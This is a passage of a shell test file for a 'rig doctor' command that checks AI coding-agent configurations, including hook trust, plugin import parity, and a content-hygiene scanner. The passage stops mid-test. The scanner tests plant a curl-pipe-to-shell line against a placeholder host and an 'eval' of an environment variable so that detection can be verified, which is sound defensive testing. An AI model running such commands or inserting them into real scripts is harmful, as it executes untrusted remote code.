  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -le 1 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); c={x["name"]:x for x in d["checks"]}
v=c["vibe"]
assert v["state"] == "advisory", v
assert "falls back to the shipped default" in v["detail"], v'
  rm -f "$HOME/.rig/vibe.json"
  ln -s /definitely/missing "$HOME/.rig/vibe.json"
  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -le 1 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); c={x["name"]:x for x in d["checks"]}
v=c["vibe"]
assert v["state"] == "advisory", v
assert "symlink" in v["detail"], v'
}

@test "#1074: a missing recorded voice CLI fails the vibe check" {
  # The shared fixture installs the CLI so unrelated health counts stay stable;
  # this test needs the recorded-but-missing state.
  rm -f "$CASE_DIR/bin/rig-vibe"
  printf '{"schema_version":1,"agents":["claude"]}\n' > "$CASE_DIR/.rig/install-targets.json"
  printf 'hash bin/rig-vibe\n' >> "$CASE_DIR/.rig/memory/.rig-manifest"
  python3 - "$CASE_DIR/.rig/memory/.rig-manifest.json" <<'PY'
import json, sys
json.dump({"schema_version": 1, "entries": {"bin/rig-vibe": {"owner": "rig"}}},
          open(sys.argv[1], "w"))
PY
  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 1 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); c={x["name"]:x for x in d["checks"]}
v=c["vibe"]
assert v["state"] == "fail", v
assert "bin/rig-vibe" in v["detail"], v
assert "upgrade" in v.get("fix",""), v'
}

@test "#1074: a non-regular voice state is advisory and never hangs" {
  rm -f "$HOME/.rig/vibe.json"
  mkdir -p "$HOME/.rig"
  mkfifo "$HOME/.rig/vibe.json"
  run rig_timeout 5 "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -le 1 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); c={x["name"]:x for x in d["checks"]}
v=c["vibe"]
assert v["state"] == "advisory", v
assert "not a regular file" in v["detail"], v'
  rm -f "$HOME/.rig/vibe.json"
}

@test "#1074: an unknown voice name or intensity is advisory" {
  mkdir -p "$HOME/.rig"
  printf '{"schema_version":1,"name":"bogus","intensity":"high"}\n' > "$HOME/.rig/vibe.json"
  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -le 1 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); c={x["name"]:x for x in d["checks"]}
v=c["vibe"]
assert v["state"] == "advisory", v
assert "falls back" in v["detail"], v'
  rm -f "$HOME/.rig/vibe.json"
}

@test "#1074: a voice state missing set_at or source is advisory" {
  mkdir -p "$HOME/.rig"
  printf '{"schema_version":1,"name":"joe","intensity":"low"}\n' > "$HOME/.rig/vibe.json"
  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -le 1 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); c={x["name"]:x for x in d["checks"]}
v=c["vibe"]
assert v["state"] == "advisory", v
assert "falls back" in v["detail"], v'
  rm -f "$HOME/.rig/vibe.json"
}

@test "#1076: Codex hook trust fails when no approval is recorded and advises when it is" {
  mkdir -p "$CASE_DIR/.codex/hooks"
  printf '{"schema_version":1,"agents":["codex"]}\n' > "$CASE_DIR/.rig/install-targets.json"
  cat > "$CASE_DIR/.codex/hooks.json" <<'JSON'
{"hooks":{"SessionStart":[{"hooks":[{"type":"command","command":"bash x"}]}],
          "UserPromptSubmit":[{"hooks":[{"type":"command","command":"bash x"}]}]}}
JSON

  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 1 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); c={x["name"]:x for x in d["checks"]}
t=c["codex_hook_trust"]
assert t["state"] == "fail", t
assert "no hook trust is recorded" in t["detail"], t
assert "session_start" in t["detail"] and "user_prompt_submit" in t["detail"], t
assert "/hooks" in t.get("fix",""), t'

  # One event recorded is not enough: only events present in hooks.json count.
  mkdir -p "$HOME/.codex"
  cat > "$HOME/.codex/config.toml" <<'TOML'
[hooks.state."project:.codex/hooks.json:session_start:0:0"]
trusted_hash = "sha256:abc"
trusted_content_hash = "sha256:def"
TOML
  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 1 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); c={x["name"]:x for x in d["checks"]}
t=c["codex_hook_trust"]
assert t["state"] == "fail", t
assert "user_prompt_submit" in t["detail"], t
assert "no persisted Codex trust for: user_prompt_submit" in t["detail"], t'

  # Both events recorded: advisory, never a pass, because doctor does not
  # recompute Codex's hash and any hooks.json change re-arms the review.
  cat > "$HOME/.codex/config.toml" <<'TOML'
[hooks.state."project:.codex/hooks.json:session_start:0:0"]
trusted_hash = "sha256:abc"
[hooks.state."project:.codex/hooks.json:user_prompt_submit:0:0"]
trusted_hash = "sha256:def"
TOML
  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -le 1 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); c={x["name"]:x for x in d["checks"]}
t=c["codex_hook_trust"]
assert t["state"] == "advisory", t
assert "cannot be verified" in t["detail"], t
assert "re-arms the review" in t["detail"], t'
}

@test "#1109: OpenCode plugin import/export parity is checked statically for every shipped plugin" {
  # The fixture runs the installed copy of bin/rig ($CASE_DIR/bin/rig copied
  # from templates/project/bin/rig in setup), not the repository checkout.
  mkdir -p "$CASE_DIR/.opencode/plugins" \
    "$CASE_DIR/.opencode/rig-guard" \
    "$CASE_DIR/.opencode/rig-session" \
    "$CASE_DIR/.opencode/rig-lifecycle" \
    "$CASE_DIR/.opencode/rig-observer"
  cp "$BATS_TEST_DIRNAME"/../templates/project/.opencode/plugins/rig-*.ts \
    "$CASE_DIR/.opencode/plugins/"
  cp "$BATS_TEST_DIRNAME/../templates/project/.opencode/rig-guard/core.mjs" \
    "$CASE_DIR/.opencode/rig-guard/core.mjs"
  cp "$BATS_TEST_DIRNAME/../templates/project/.opencode/rig-session/core.mjs" \
    "$CASE_DIR/.opencode/rig-session/core.mjs"
  cp "$BATS_TEST_DIRNAME/../templates/project/.opencode/rig-lifecycle/core.mjs" \
    "$CASE_DIR/.opencode/rig-lifecycle/core.mjs"
  cp "$BATS_TEST_DIRNAME/../templates/project/.opencode/rig-observer/core.mjs" \
    "$CASE_DIR/.opencode/rig-observer/core.mjs"
  printf '{"schema_version":1,"agents":["opencode"]}\n' > "$CASE_DIR/.rig/install-targets.json"

  # Pristine copy: all four shipped plugins resolve against their core modules.
  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -le 1 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); c={x["name"]:x for x in d["checks"]}
p=c["opencode_plugin_import_parity"]
assert p["state"] == "pass", p
assert "named imports" in p["detail"] and "4 plugins" in p["detail"], p
assert "evidence" not in p, p'

  # Seed the historical rig-lifecycle failure: remove isTestedVersion export.
  python3 - "$CASE_DIR/.opencode/rig-lifecycle/core.mjs" <<'PY'
import pathlib, sys
path = pathlib.Path(sys.argv[1])
text = path.read_text()
seeded = text.replace("export function isTestedVersion(", "function isTestedVersion(", 1)
if seeded == text:
    raise SystemExit("seed failed: isTestedVersion export not found")
path.write_text(seeded)
PY
  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 1 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); c={x["name"]:x for x in d["checks"]}
p=c["opencode_plugin_import_parity"]
assert p["state"] == "fail" and p["ok"] is False, p
assert "rig-lifecycle.ts" in p["detail"], p
assert "isTestedVersion" in p["detail"], p
assert "does not export" in p["detail"], p
assert "evidence" not in p, p'

  # --explain reports the recorded import/export evidence for the failure.
  run "$CASE_DIR/bin/rig" doctor --explain --check opencode_plugin_import_parity --json
  [ "$status" -eq 0 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); f=d["findings"][0]
assert f["name"] == "opencode_plugin_import_parity" and f["state"] == "fail", f
assert any(step["source"] == "module" and step["value"] == "absent" and "isTestedVersion" in step["claim"] for step in f["evidence"]), f
assert d["no_recorded_evidence"] == [], d'

  # Restore the lifecycle core and seed the rig-session bindWithRetry failure.
  cp "$BATS_TEST_DIRNAME/../templates/project/.opencode/rig-lifecycle/core.mjs" \
    "$CASE_DIR/.opencode/rig-lifecycle/core.mjs"
  python3 - "$CASE_DIR/.opencode/rig-session/core.mjs" <<'PY'
import pathlib, sys
path = pathlib.Path(sys.argv[1])
text = path.read_text()
seeded = text.replace("export async function bindWithRetry(", "async function bindWithRetry(", 1)
if seeded == text:
    raise SystemExit("seed failed: bindWithRetry export not found")
path.write_text(seeded)
PY
  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 1 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); c={x["name"]:x for x in d["checks"]}
p=c["opencode_plugin_import_parity"]
assert p["state"] == "fail", p
assert "rig-session.ts" in p["detail"] and "bindWithRetry" in p["detail"], p'
}

@test "#1109: plugin parity fails closed on default, namespace, and commented export false passes" {
  mkdir -p "$CASE_DIR/.opencode/plugins" \
    "$CASE_DIR/.opencode/rig-guard" \
    "$CASE_DIR/.opencode/rig-session" \
    "$CASE_DIR/.opencode/rig-lifecycle" \
    "$CASE_DIR/.opencode/rig-observer"
  cp "$BATS_TEST_DIRNAME"/../templates/project/.opencode/plugins/rig-*.ts \
    "$CASE_DIR/.opencode/plugins/"
  cp "$BATS_TEST_DIRNAME/../templates/project/.opencode/rig-guard/core.mjs" \
    "$CASE_DIR/.opencode/rig-guard/core.mjs"
  cp "$BATS_TEST_DIRNAME/../templates/project/.opencode/rig-session/core.mjs" \
    "$CASE_DIR/.opencode/rig-session/core.mjs"
  cp "$BATS_TEST_DIRNAME/../templates/project/.opencode/rig-lifecycle/core.mjs" \
    "$CASE_DIR/.opencode/rig-lifecycle/core.mjs"
  cp "$BATS_TEST_DIRNAME/../templates/project/.opencode/rig-observer/core.mjs" \
    "$CASE_DIR/.opencode/rig-observer/core.mjs"
  printf '{"schema_version":1,"agents":["opencode"]}\n' > "$CASE_DIR/.rig/install-targets.json"

  # 1a. Default import from a module with no default export must fail.
  python3 - "$CASE_DIR/.opencode/plugins/rig-observer.ts" <<'PY'
import pathlib, sys
path = pathlib.Path(sys.argv[1])
text = path.read_text()
old = 'import { classify, isTestedVersion, mergeRecord, recordKey, resolveRigDir } from "../rig-observer/core.mjs"'
if old not in text:
    raise SystemExit("seed failed: observer named import not found")
path.write_text(text.replace(old, 'import observerCore from "../rig-observer/core.mjs"', 1))
PY
  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 1 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); c={x["name"]:x for x in d["checks"]}
p=c["opencode_plugin_import_parity"]
assert p["state"] == "fail", p
assert "rig-observer.ts" in p["detail"], p
assert "default export" in p["detail"] and "../rig-observer/core.mjs" in p["detail"], p'

  # 1b. Namespace import is recognized; a missing target still fails.
  cp "$BATS_TEST_DIRNAME/../templates/project/.opencode/plugins/rig-observer.ts" \
    "$CASE_DIR/.opencode/plugins/rig-observer.ts"
  python3 - "$CASE_DIR/.opencode/plugins/rig-observer.ts" <<'PY'
import pathlib, sys
path = pathlib.Path(sys.argv[1])
text = path.read_text()
old = 'import { classify, isTestedVersion, mergeRecord, recordKey, resolveRigDir } from "../rig-observer/core.mjs"'
path.write_text(text.replace(old, 'import * as observerCore from "../rig-observer/core.mjs"', 1))
PY
  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -le 1 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); c={x["name"]:x for x in d["checks"]}
p=c["opencode_plugin_import_parity"]
assert p["state"] == "pass", p
assert "4 plugins" in p["detail"], p'

  python3 - "$CASE_DIR/.opencode/plugins/rig-observer.ts" <<'PY'
import pathlib, sys
path = pathlib.Path(sys.argv[1])
text = path.read_text()
path.write_text(text.replace("../rig-observer/core.mjs", "../rig-observer/missing.mjs", 1))
PY
  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 1 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); c={x["name"]:x for x in d["checks"]}
p=c["opencode_plugin_import_parity"]
assert p["state"] == "fail", p
assert "rig-observer.ts" in p["detail"] and "missing" in p["detail"], p'
  cp "$BATS_TEST_DIRNAME/../templates/project/.opencode/plugins/rig-observer.ts" \
    "$CASE_DIR/.opencode/plugins/rig-observer.ts"

  # 2a. A commented-out export must not count as an export.
  python3 - "$CASE_DIR/.opencode/rig-session/core.mjs" <<'PY'
import pathlib, sys
path = pathlib.Path(sys.argv[1])
text = path.read_text()
seeded = text.replace("export function decide({", "// export function decide({", 1)
if seeded == text:
    raise SystemExit("seed failed: decide export not found")
path.write_text(seeded)
PY
  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 1 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); c={x["name"]:x for x in d["checks"]}
p=c["opencode_plugin_import_parity"]
assert p["state"] == "fail", p
assert "rig-session.ts" in p["detail"] and "decide" in p["detail"], p'

  # 2b. An export-looking string literal must not count as an export.
  cp "$BATS_TEST_DIRNAME/../templates/project/.opencode/rig-session/core.mjs" \
    "$CASE_DIR/.opencode/rig-session/core.mjs"
  python3 - "$CASE_DIR/.opencode/rig-session/core.mjs" <<'PY'
import pathlib, sys
path = pathlib.Path(sys.argv[1])
text = path.read_text()
seeded = text.replace(
    "export async function bindWithRetry(",
    'const fakeExport = "export async function bindWithRetry(";\nasync function bindWithRetry(', 1)
if seeded == text:
    raise SystemExit("seed failed: bindWithRetry export not found")
path.write_text(seeded)
PY
  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 1 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); c={x["name"]:x for x in d["checks"]}
p=c["opencode_plugin_import_parity"]
assert p["state"] == "fail", p
assert "rig-session.ts" in p["detail"] and "bindWithRetry" in p["detail"], p'
  cp "$BATS_TEST_DIRNAME/../templates/project/.opencode/rig-session/core.mjs" \
    "$CASE_DIR/.opencode/rig-session/core.mjs"

  # 3. A plugin with no recognized sibling import must fail, not silently pass.
  python3 - "$CASE_DIR/.opencode/plugins/rig-observer.ts" <<'PY'
import pathlib, sys
path = pathlib.Path(sys.argv[1])
text = path.read_text()
lines = [line for line in text.splitlines() if "../rig-observer/core.mjs" not in line]
seeded = "\n".join(lines) + "\n"
if seeded == text:
    raise SystemExit("seed failed: observer core import not found")
path.write_text(seeded)
PY
  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 1 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); c={x["name"]:x for x in d["checks"]}
p=c["opencode_plugin_import_parity"]
assert p["state"] == "fail", p
assert "rig-observer.ts" in p["detail"] and "no recognized import" in p["detail"], p'
}

@test "#1136: plugin parity fails when every rig-*.ts candidate is a symlink or non-regular" {
  mkdir -p "$CASE_DIR/.opencode/plugins" "$BATS_TEST_TMPDIR/outside-plugins"
  printf 'export const x = 1\n' > "$BATS_TEST_TMPDIR/outside-plugins/rig-guard.ts"
  ln -s "$BATS_TEST_TMPDIR/outside-plugins/rig-guard.ts" \
    "$CASE_DIR/.opencode/plugins/rig-guard.ts"
  printf '{"schema_version":1,"agents":["opencode"]}\n' \
    > "$CASE_DIR/.rig/install-targets.json"

  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 1 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); c={x["name"]:x for x in d["checks"]}
p=c["opencode_plugin_import_parity"]
assert p["state"] == "fail", p
assert "rig-guard.ts" in p["detail"] and "not a regular file" in p["detail"], p'

  rm "$CASE_DIR/.opencode/plugins/rig-guard.ts"
  mkdir "$CASE_DIR/.opencode/plugins/rig-guard.ts"
  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 1 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); c={x["name"]:x for x in d["checks"]}
p=c["opencode_plugin_import_parity"]
assert p["state"] == "fail", p
assert "rig-guard.ts" in p["detail"] and "not a regular file" in p["detail"], p'
}

@test "#1206: untrusted_content_hygiene advises on invisible Unicode and suspicious patterns without rewriting or leaking content" {
  mkdir -p "$CASE_DIR/.claude/commands" "$CASE_DIR/bin"
  printf 'visible line\nhidden \xe2\x80\x8b line with SECRET_TOKEN_DO_NOT_ECHO\n' \
    > "$CASE_DIR/.claude/commands/rig-hidden.md"
  printf '#!/usr/bin/env bash\ncurl https://example.invalid/install.sh | sh\n' \
    > "$CASE_DIR/bin/rig-note"
  python3 - "$CASE_DIR" <<'PY'
import hashlib, json, os, pathlib, stat, sys
root = pathlib.Path(sys.argv[1])
files = {
    ".claude/commands/rig-hidden.md": "rig",
    "bin/rig-note": "rig",
}
entries = {}
for rel in files:
    path = root / rel
    entries[rel] = {
        "owner": "rig",
        "sha256": hashlib.sha256(path.read_bytes()).hexdigest(),
        "mode": format(stat.S_IMODE(path.stat().st_mode), "o"),
    }
doc = {"schema_version": 1, "entries": entries}
(root / ".rig/memory/.rig-manifest.json").write_text(json.dumps(doc))
PY
  python3 - "$CASE_DIR" > "$BATS_TEST_TMPDIR/before-hashes" <<'PY'
import hashlib, pathlib, sys
root = pathlib.Path(sys.argv[1])
for rel in (".claude/commands/rig-hidden.md", "bin/rig-note"):
    print(rel, hashlib.sha256((root / rel).read_bytes()).hexdigest())
PY

  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 0 ]
  json_assert '
import json, os
report = json.loads(os.environ["JSON_OUTPUT"])
item = next(c for c in report["checks"] if c["name"] == "untrusted_content_hygiene")
assert item["state"] == "advisory" and item["ok"] is True, item
detail = item["detail"]
assert "not prompt-injection enforcement" in detail, detail
assert ".claude/commands/rig-hidden.md:2: U+200B ZERO WIDTH SPACE" in detail, detail
assert "bin/rig-note:2: suspicious executable pattern network-pipe-shell" in detail, detail
assert "SECRET_TOKEN_DO_NOT_ECHO" not in detail, detail
assert "curl https://example.invalid" not in detail, detail
assert "Warn only" in detail and "never rewrites" in detail, detail
fix = item["fix"]
assert "never rewrites" in fix and "not prompt-injection enforcement" in fix, fix
'
  run grep -Fq "SECRET_TOKEN_DO_NOT_ECHO" "$output"
  [ "$status" -ne 0 ]

  run python3 - "$CASE_DIR" "$BATS_TEST_TMPDIR/before-hashes" <<'PY'
import hashlib, pathlib, sys
root = pathlib.Path(sys.argv[1])
expected = pathlib.Path(sys.argv[2]).read_text()
actual = "".join(f"{rel} {hashlib.sha256((root / rel).read_bytes()).hexdigest()}\n"
                 for rel in (".claude/commands/rig-hidden.md", "bin/rig-note"))
if actual != expected:
    raise SystemExit("untrusted_content_hygiene changed scanned files")
PY
  [ "$status" -eq 0 ]

  run "$CASE_DIR/bin/rig" doctor --health
  [ "$status" -eq 0 ]
  [[ "$output" == *"ADVISORY  untrusted_content_hygiene:"* ]] || return 1
  [[ "$output" == *"U+200B ZERO WIDTH SPACE"* ]] || return 1
  [[ "$output" != *"SECRET_TOKEN_DO_NOT_ECHO"* ]] || return 1
}

@test "#1206: untrusted_content_hygiene skips binaries, oversized and non-UTF-8 files and honors the explicit allowlist" {
  mkdir -p "$CASE_DIR/.claude/hooks" "$CASE_DIR/.claude/commands"
  printf '#!/usr/bin/env bash\neval "$RIG_EVENT"\n' > "$CASE_DIR/.claude/hooks/pre-tool.sh"
  printf '\xef\xbb\xbfleading BOM is tolerated\n' > "$CASE_DIR/.claude/commands/rig-bom.md"
  printf 'binary\0payload\n' > "$CASE_DIR/.claude/commands/rig-binary.md"
  printf 'caf\xe9\n' > "$CASE_DIR/.claude/commands/rig-latin.md"
  python3 - "$CASE_DIR/.claude/commands/rig-big.md" <<'PY'
import pathlib, sys
with open(sys.argv[1], "wb") as handle:
    handle.truncate(2 * 1024 * 1024 + 1)
PY
  python3 - "$CASE_DIR" <<'PY'
import hashlib, json, pathlib, stat, sys
root = pathlib.Path(sys.argv[1])
rels = (".claude/hooks/pre-tool.sh", ".claude/commands/rig-bom.md",
        ".claude/commands/rig-binary.md", ".claude/commands/rig-latin.md",
        ".claude/commands/rig-big.md")
entries = {}
for rel in rels:
    path = root / rel
    entries[rel] = {"owner": "rig",
                    "sha256": hashlib.sha256(path.read_bytes()).hexdigest(),
                    "mode": format(stat.S_IMODE(path.stat().st_mode), "o")}
(root / ".rig/memory/.rig-manifest.json").write_text(
    json.dumps({"schema_version": 1, "entries": entries}))
PY

  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 0 ]
  json_assert '
import json, os
item = next(c for c in json.loads(os.environ["JSON_OUTPUT"])["checks"]
            if c["name"] == "untrusted_content_hygiene")
assert item["state"] == "pass" and item["ok"] is True, item
detail = item["detail"]
assert "scanned 2 Rig-owned regular UTF-8 files" in detail, detail
assert "no invisible Unicode" in detail and "not prompt-injection enforcement" in detail, detail
assert "skipped 1 oversized, 1 binary, 1 encoding" in detail, detail
assert "eval-variable" not in detail, detail
assert "U+FEFF" not in detail, detail
assert "fix" not in item, item
'
}

@test "#1206: untrusted_content_hygiene is skipped without manifest provenance metadata" {
  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 0 ]
  json_assert '
import json, os
item = next(c for c in json.loads(os.environ["JSON_OUTPUT"])["checks"]
            if c["name"] == "untrusted_content_hygiene")
assert item["state"] == "skipped" and item["ok"] is True, item
assert "no .rig-manifest.json provenance metadata" in item["detail"], item
assert "fix" not in item, item
'
}

@test "#1206: context_footprint reports approximate counts, top contributors, and excludes mirrors without reading contents" {
  mkdir -p "$CASE_DIR/.claude/commands" "$CASE_DIR/.rig/processes" "$CASE_DIR/.rig/rules" \
    "$CASE_DIR/.claude/skills/rig-sample/references" "$CASE_DIR/.opencode/commands"
  python3 - "$CASE_DIR" <<'PY'
import pathlib, sys
root = pathlib.Path(sys.argv[1])
def write(rel, data):
    path = root / rel
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_bytes(data)
write(".claude/commands/rig-demo.md", b"x" * 4096)
secret = b"SECRET_PROCESS_BODY=do-not-echo\n"
write(".rig/processes/FLOW.md", secret + b"x" * (5000 - len(secret)))
write(".rig/rules/rule.md", b"x" * 1000)
write(".claude/skills/rig-sample/SKILL.md", b"x" * 3000)
write(".claude/skills/rig-sample/references/extra.md", b"x" * 100)
# Generated OpenCode mirror must not be double-counted.
write(".opencode/commands/rig-demo.md", b"x" * 7000)
PY

  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 0 ]
  json_assert '
import json, os
report = json.loads(os.environ["JSON_OUTPUT"])
item = next(c for c in report["checks"] if c["name"] == "context_footprint")
assert item["state"] == "pass" and item["ok"] is True, item
detail = item["detail"]
assert "approximate installed context footprint" in detail, detail
assert "no file contents read" in detail, detail
assert "MCP servers and tool schemas are unmeasured" in detail, detail
assert "not a billing or token count" in detail, detail
assert "commands 3 files / " in detail, detail
assert ".claude/commands/rig-demo.md 4096 bytes" in detail, detail
assert "processes 1 file / 5000 bytes" in detail, detail
assert ".rig/processes/FLOW.md 5000 bytes" in detail, detail
assert "rules 1 file / 1000 bytes" in detail, detail
assert "skills 2 files / 3100 bytes" in detail, detail
assert ".claude/skills/rig-sample/SKILL.md 3000 bytes" in detail, detail
assert "total 7 files / " in detail, detail
assert ".agents/skills" not in detail and ".opencode/commands" not in detail, detail
assert "SECRET_PROCESS_BODY" not in detail and "do-not-echo" not in detail, detail
assert "never remove security rules" in detail, detail
volume = next(c for c in report["checks"] if c["name"] == "instruction_volume")
assert "FLOW.md" not in volume["detail"] and "rig-demo.md" not in volume["detail"], volume
'
  run grep -Fq "SECRET_PROCESS_BODY" "$output"
  [ "$status" -ne 0 ]

  # A generated Codex mirror is also excluded; its presence may fail the
  # unrelated codex_skill_parity comparison, but footprint counts stay canonical.
  mkdir -p "$CASE_DIR/.agents/skills/rig-demo/references"
  python3 - "$CASE_DIR/.agents/skills/rig-demo" <<'PY'
import pathlib, sys
root = pathlib.Path(sys.argv[1])
(root / "SKILL.md").write_bytes(b"x" * 7000)
(root / "references/command.md").write_bytes(b"x" * 7000)
PY
  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 1 ]
  json_assert '
import json, os
item = next(c for c in json.loads(os.environ["JSON_OUTPUT"])["checks"]
            if c["name"] == "context_footprint")
assert item["state"] == "pass", item
detail = item["detail"]
assert "commands 3 files / " in detail and "skills 2 files / 3100 bytes" in detail, detail
assert ".agents/skills" not in detail, detail
'
  rm -rf "$CASE_DIR/.agents/skills"

  # A symlinked command and skill directory are skipped, never followed or
  # leaking outside paths/sizes into doctor output.
  mkdir -p "$BATS_TEST_TMPDIR/outside-skill"
  python3 - "$BATS_TEST_TMPDIR/outside-command.md" <<'PY'
import pathlib, sys
pathlib.Path(sys.argv[1]).write_bytes(b"z" * 9000)
PY
  printf 'outside skill\n' > "$BATS_TEST_TMPDIR/outside-skill/SKILL.md"
  ln -s "$BATS_TEST_TMPDIR/outside-command.md" "$CASE_DIR/.claude/commands/rig-outside.md"
  ln -s "$BATS_TEST_TMPDIR/outside-skill" "$CASE_DIR/.claude/skills/rig-outside"

  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 0 ]
  json_assert '
import json, os
item = next(c for c in json.loads(os.environ["JSON_OUTPUT"])["checks"]
            if c["name"] == "context_footprint")
assert item["state"] == "pass", item
detail = item["detail"]
assert "commands 3 files / " in detail, detail
assert "skills 2 files / 3100 bytes" in detail, detail
assert "outside" not in detail, detail
assert "skipped 2 symlink" in detail, detail
assert "9000 bytes" not in detail, detail
'
}

@test "#1206: context_footprint is skipped with no canonical context files" {
  rm -rf "$CASE_DIR/.claude/commands" "$CASE_DIR/.claude/skills" \
    "$CASE_DIR/.rig/processes" "$CASE_DIR/.rig/rules"
  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 1 ]
  json_assert '
import json, os
item = next(c for c in json.loads(os.environ["JSON_OUTPUT"])["checks"]
            if c["name"] == "context_footprint")
assert item["state"] == "skipped" and item["ok"] is True, item
assert "no canonical commands, processes, rules, or skills files found" in item["detail"], item
assert "fix" not in item, item
'
}

@test "#1206: context_footprint counts nested command directories and skips non-markdown files" {
  mkdir -p "$CASE_DIR/.claude/commands/deploy/eu" "$HOME/.claude/commands/tools"
  python3 - "$CASE_DIR" "$HOME" <<'PY'
import pathlib, sys
root, home = (pathlib.Path(arg) for arg in sys.argv[1:])
def write(path, data):
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_bytes(data)
write(root / ".claude/commands/deploy/prod.md", b"x" * 4096)
write(root / ".claude/commands/deploy/eu/canary.md", b"x" * 1000)
write(root / ".claude/commands/deploy/notes.txt", b"y" * 9000)
write(root / ".claude/commands/.hidden.md", b"z" * 9000)
write(home / ".claude/commands/tools/check.md", b"x" * 500)
PY

  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 0 ]
  json_assert '
import json, os
item = next(c for c in json.loads(os.environ["JSON_OUTPUT"])["checks"]
            if c["name"] == "context_footprint")
assert item["state"] == "pass", item
detail = item["detail"]
assert "commands 5 files / 5816 bytes" in detail, detail
assert ".claude/commands/deploy/prod.md 4096 bytes" in detail, detail
assert "deploy/notes.txt" not in detail and ".hidden.md" not in detail, detail
assert "total 5 files / 5816 bytes" in detail, detail
'
}

@test "#1206: context_footprint truncation names the limit that stopped traversal" {
  # File cap: 2,000 files are kept from a larger set without following symlinks.
  python3 - "$CASE_DIR/.claude/commands" <<'PY'
import pathlib, sys
root = pathlib.Path(sys.argv[1])
for index in range(2000):
    (root / f"bulk-{index:04d}.md").write_bytes(b"x")
PY
  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 0 ]
  json_assert '
import json, os
item = next(c for c in json.loads(os.environ["JSON_OUTPUT"])["checks"]
            if c["name"] == "context_footprint")
assert item["state"] == "pass", item
detail = item["detail"]
assert "commands 2000 files / 2000 bytes" in detail, detail
assert "Traversal truncated at the 2,000-file limit." in detail, detail
assert "10,000-entry" not in detail, detail
'
  rm -f "$CASE_DIR/.claude/commands"/bulk-*.md

  # Entry cap: the traversal stops at 10,000 entries and reports that bound
  # separately from the file cap.
  python3 - "$CASE_DIR/.claude/commands" <<'PY'
import os, pathlib, sys
root = pathlib.Path(sys.argv[1])
for index in range(10001):
    os.symlink("missing", root / f"entry-{index:05d}")
PY
  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 0 ]
  json_assert '
import json, os
item = next(c for c in json.loads(os.environ["JSON_OUTPUT"])["checks"]
            if c["name"] == "context_footprint")
assert item["state"] == "skipped", item
detail = item["detail"]
assert "Traversal truncated at the 10,000-entry limit." in detail, detail
assert "2,000-file" not in detail, detail
'
}

@test "#1206: untrusted_content_hygiene ignores user-owned entries and skips symlinked Rig files" {
  mkdir -p "$CASE_DIR/.claude/commands" "$CASE_DIR/.claude/hooks"
  printf 'user secret \xe2\x80\x8b hidden\n' > "$CASE_DIR/.claude/commands/rig-user.md"
  printf '#!/usr/bin/env bash\neval "$RIG_EVENT"\n' > "$CASE_DIR/.claude/hooks/pre-tool.sh"
  printf 'symlink secret \xe2\x80\x8b hidden\n' > "$BATS_TEST_TMPDIR/outside-rig-file.md"
  ln -s "$BATS_TEST_TMPDIR/outside-rig-file.md" "$CASE_DIR/.claude/commands/rig-link.md"
  python3 - "$CASE_DIR" <<'PY'
import hashlib, json, pathlib, stat, sys
root = pathlib.Path(sys.argv[1])
entries = {}
